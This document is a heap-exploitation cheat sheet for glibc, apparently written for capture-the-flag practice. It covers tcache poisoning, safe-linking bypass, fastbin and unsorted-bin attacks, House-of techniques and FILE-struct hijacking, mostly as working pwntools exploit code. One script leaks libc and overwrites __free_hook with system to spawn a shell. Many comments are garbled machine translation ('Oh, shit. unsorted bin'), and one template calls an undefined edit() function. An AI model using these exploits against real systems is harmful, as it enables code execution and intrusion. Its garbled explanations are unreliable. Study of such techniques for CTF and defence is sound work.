# Heap Exploitation (Heap Pwn)

## glibc Version Differences (Must Read)

All heap exploitation techniques are tightly bound to the glibc version. First, confirm your version:
```bash
./libc.so.6 | head -1
# GNU C Library (Ubuntu GLIBC 2.31-0ubuntu9.9) stable release version 2.31.

# or strings
strings ./libc.so.6 | grep "GNU C Library"
```
| glibc Version | Key Changes | Impact |
|---------------|-------------|--------|
| 2.26 and earlier | No tcache | unsorted/fastbin are the primary targets |
| 2.27 | **Introduced tcache** | tcache poisoning is extremely simple |
| 2.29 | Unsorted bin unlink hardening (chunk size check) | Unsorted bin attack removed |
| 2.31 | tcache multi-check (key field) | tcache poisoning slightly more complex |
| 2.32 | **safe-linking** (fd pointer XOR PROTECT_PTR) | Requires leaking heap base first |
| 2.34 | **Removed __free_hook / __malloc_hook** | Must pivot to FILE struct / exit handlers |
| 2.35+ | Further hardening | Same as 2.34, FILE path still viable |

## tcache poisoning (2.27 - 2.31)

### Principle

tcache is a per-thread cache; each size class has a single linked list (only fd).
Double-free checks before 2.29 only verified if the list head was itself, without traversing.

### Exploitation Template (2.27 - 2.31)
```python
from pwn import *

p = process('./vuln')
libc = ELF('./libc.so.6')

def add(idx, size, data=b'a'):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'idx: ', str(idx).encode())
    p.sendlineafter(b'size: ', str(size).encode())
    p.sendafter(b'data: ', data)

def free(idx):
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'idx: ', str(idx).encode())

def show(idx):
    p.sendlineafter(b'> ', b'3')
    p.sendlineafter(b'idx: ', str(idx).encode())
    return p.recvline().strip()

# === Step 1: leak libc base ===
# The application is greater than tcache Scope chunk（>0x408），free In unsorted bin，Residues main_arena Pointer
for i in range(8):
    add(i, 0x80)
add(8, 0x80)  # Prevent merger
for i in range(7):
    free(i)
free(7)       # I'm sorry. 8 - Oh, shit. unsorted bin，fd/bk Point main_arena+96
add(9, 0x80)  # Cut back some of that, keep it. fd
leak = u64(show(9).ljust(8, b'\x00'))
libc.address = leak - 0x3ebca0  # main_arena+96 Offset，glibc 2.27 amd64
log.success(f'libc = {hex(libc.address)}')

# === Step 2: tcache poisoning → Write __free_hook ===
add(10, 0x30)
add(11, 0x30)
free(10)
free(11)
# Use it. UAF Change chunk11 It's... fd Point __free_hook
edit(11, p64(libc.sym['__free_hook']))
add(12, 0x30)  # Checkout chunk11
add(13, 0x30, p64(libc.sym['system']))  # It's just... __free_hook Address, write. system

# Trigger：free One of the elements is: "/bin/sh\x00" It's... chunk
add(14, 0x30, b'/bin/sh\x00')
free(14)

p.interactive()
```
## safe-linking bypass (2.32+)
```text
Rationale：tcache/fastbin It's... fd By PROTECT_PTR Different or different：
    PROTECT_PTR(pos, ptr) = (pos >> 12) ^ ptr

Around：
1. I have to. leak A stack of addresses（heap base）
2. Calculate obfuscated Value：fake_fd_obf = (chunk_addr >> 12) ^ target
3. Write it in.
```

```python
def protect_ptr(pos, ptr):
    return (pos >> 12) ^ ptr

# leak heap base（unsorted bin Residues / tcache fd Residues）
heap_base = leaked_heap & ~0xfff

# poisoning
fake_fd = protect_ptr(heap_base + chunk_off, target_addr)
edit(chunk_id, p64(fake_fd))
```
## Fastbin Attack (Traditional, primarily for versions up to 2.26)
```text
Key points：
1. fastbin Single-chain watch (only) fd），None size Except for the check. chunk size It has to match.
2. 2.27 Back tcache Priority，fastbin Only tcache It's full.
3. Still need to fake one that looks like it. chunk Memory（size Fields = Real chunk size，± Some）
```

```python
# double free
add(0, 0x60)
add(1, 0x60)
free(0)
free(1)
free(0)  # fastbin: 0 → 1 → 0

# - Put it on. fd Replace with fake chunk（Request fake_addr + 8 - It's a virgin. size Byte Match 0x70）
add(2, 0x60, p64(fake_addr))
add(3, 0x60)
add(4, 0x60)  # Checkout fake_addr - It's a virgin. chunk
```
## Unsorted Bin Attack (Only up to version 2.28)
```text
Principle: Write any address as main_arena+88
2.29 - I'm up and up. bck->fd == victim The check, it's not gonna go anywhere.
Purpose: Override global_max_fast Let's get small. chunk Let's go. fastbin → Complement fastbin attack
```

```python
# Applications unsorted size chunk
add(0, 0x100)
add(1, 0x100)  # Prevention top consolidation
free(0)
# UAF Change bk Pointer is target - 0x10
edit(0, p64(0) + p64(target - 0x10))
add(2, 0x100)  # From unsorted Checkout → unlink → main_arena+88 ♪ Write to target
```

## large bin attack

```text
Rationale：large bin - Yeah. unsorted One more floor. fd_nextsize / bk_nextsize
2.32 And I'll add it. chunk size Inspection, but still available for modification global_max_fast、_IO_list_all Wait.
Advanced skills, often used House of Husk Waiting for a combination of fists
```
## House of XXX Cheat Sheet

| Name | Applicable Version | Core Idea |
|------|-------------------|-----------|
| House of Force | Up to 2.28 | Change top chunk size to a huge value → allocate at arbitrary address via malloc |
| House of Lore | All versions | Forge small bin chain → return arbitrary address |
| House of Orange | 2.23–2.30 | Modify unsorted attack to trigger `_IO_list_all` and call `_IO_flush_all_lockp` |
| House of Roman | 2.23–2.26 | 12-bit brute force + fastbin attack targeting `__malloc_hook` |
| House of Einherjar | All versions | Forge `prev_size` with `PREV_INUSE=0` → trigger backward consolidation |
| House of Botcake | 2.27+ | Combine tcache + unsorted bin to bypass tcache double free checks |
| House of Husk | 2.27+ | Modify printf's hook table (`__printf_function_table`) |
| House of Cat | 2.34+ | Exploit `_IO_wfile_seekoff` vtable, targeting versions without hooks |
| House of Apple | 2.34+ | Exploit `_IO_wfile_jumps` + `setcontext` gadget |

## Real Exploitation Steps (Generic 4-Step Process)
```text
Step 1: leak heap base
  - Applications chunk → free Present. tcache（2.32+ Reservations obfuscated fd） → show → Invert heap
  - or: request large chunk → free Present. unsorted → Cut back. → show fd

Step 2: leak libc base
  - Large chunk free Present. unsorted bin，fd/bk Residues main_arena Address
  - show → leak → libc.address = leak - main_arena_offset

Step 3: Control IP
  - 2.27-2.33: tcache/fastbin poisoning → Write __free_hook or __malloc_hook
  - 2.34+: FILE struct Attack!（_IO_2_1_stdout_ / stderr），Change vtable → _IO_wfile_jumps
  - or: hijacking exit handlers（__exit_funcs / tls_dtor_list）

Step 4: getshell
  - free_hook = system, free("/bin/sh") → shell
  - 2.34+: setcontext + 53 gadget → rop chain in heap → execve
```
## Alternative paths after disabling hooks in libc 2.34+

### FILE struct exploitation (_IO_2_1_stdout_ / _IO_2_1_stderr_)
```text
Objective: When the program is called puts/printf ♪ And then finally ♪ _IO_file_xsputn → _IO_OVERFLOW → Call vtable
Hijacking：
  1. Overwrite _IO_2_1_stderr_ It's... vtable Pointing at a fake. vtable
  2. Forger vtable，Jean. __overflow Fields Point system or setcontext
  3. Jean. fp（FILE*）♪ Before itself ♪ 8 Bytes are "/bin/sh\x00"（As system It's... rdi）
Trigger: Any puts/printf/abort/exit They're all flushed. stderr
```

### Exit handlers (`__exit_funcs` / `tls_dtor_list`)

```text
Rationale：__run_exit_handlers Through __exit_funcs Chain watch, call every one. dtor
Hijacking: Changed to a node func Pointer system，arg Point "/bin/sh"
Attention.：2.34+ I'm adding it. PTR_DEMANGLE，Yes. leak tls - Yes. fs:[0x30] guard It's worth it to be forged.
```
### tls_dtor_list (Modern)
```text
__call_tls_dtors It's like a lot of time. It's like a structure. It's like a way around. PTR_DEMANGLE
Application: the procedure leaves when it is withdrawn, as compared to FILE More common attack.
```
## pwndbg / GEF Heap Debugging Commands
```text
# pwndbg
heap              # Show Current arena All chunk
bins              # Show tcache / fastbin / unsorted / small / large bins
tcache            # Look at it alone. tcache
find_fake_fast <addr> <size>  # Find someone that can be used. fake chunk It's... fd Writing Point
vis_heap_chunks   # Visualized Stack Layout

# GEF
heap chunks
heap bins fast
heap bins tcache
heap chunk <addr>
```
## Typical pwntools Template (Heap Menu Challenge)
```python
from pwn import *

context.binary = elf = ELF('./vuln')
libc = ELF('./libc.so.6')

p = process('./vuln') if not args.REMOTE else remote('host', 1337)

# IO Packaging
def menu(choice):
    p.sendlineafter(b'choice:', str(choice).encode())

def add(idx, size, data=b'\n'):
    menu(1)
    p.sendlineafter(b'idx:', str(idx).encode())
    p.sendlineafter(b'size:', str(size).encode())
    if data != b'\n':
        p.sendafter(b'data:', data)

def free(idx):
    menu(2)
    p.sendlineafter(b'idx:', str(idx).encode())

def show(idx):
    menu(3)
    p.sendlineafter(b'idx:', str(idx).encode())
    return p.recvline().strip()

def edit(idx, data):
    menu(4)
    p.sendlineafter(b'idx:', str(idx).encode())
    p.sendafter(b'data:', data)

# === Follow-up selection of technology vaults by type of loophole ===
```
## Notes

- **glibc version is a first-class issue** — The same binary linked against libc 2.27 and libc 2.34 has completely different memory layouts.
- **tcache capacity = 7** (per size class) — You must overflow at least 7 times before spilling to the unsorted/fastbin.
- **chunk size = user request + 0x10 header**, aligned to 0x10 boundaries (when excluding the 0x10 header, the actual writable region exceeds 0x8 because the next chunk's `prev_size` is reused).
- **Remote heap spraying is unstable** — Due to the server-side fork model, each connection may have a different `brk`/`mmap` layout; randomized testing is required.
- **Do not leave unsorted bin residue in the attack chain** — If the `main_arena` pointer ends up inside an unexpected chunk, subsequent `show` outputs will be corrupted.
- **safe-linking error rate** — When calculating `PROTECT_PTR`, remember to use `pos >> 12`, where `pos` is the address being written, not the address being pointed to.
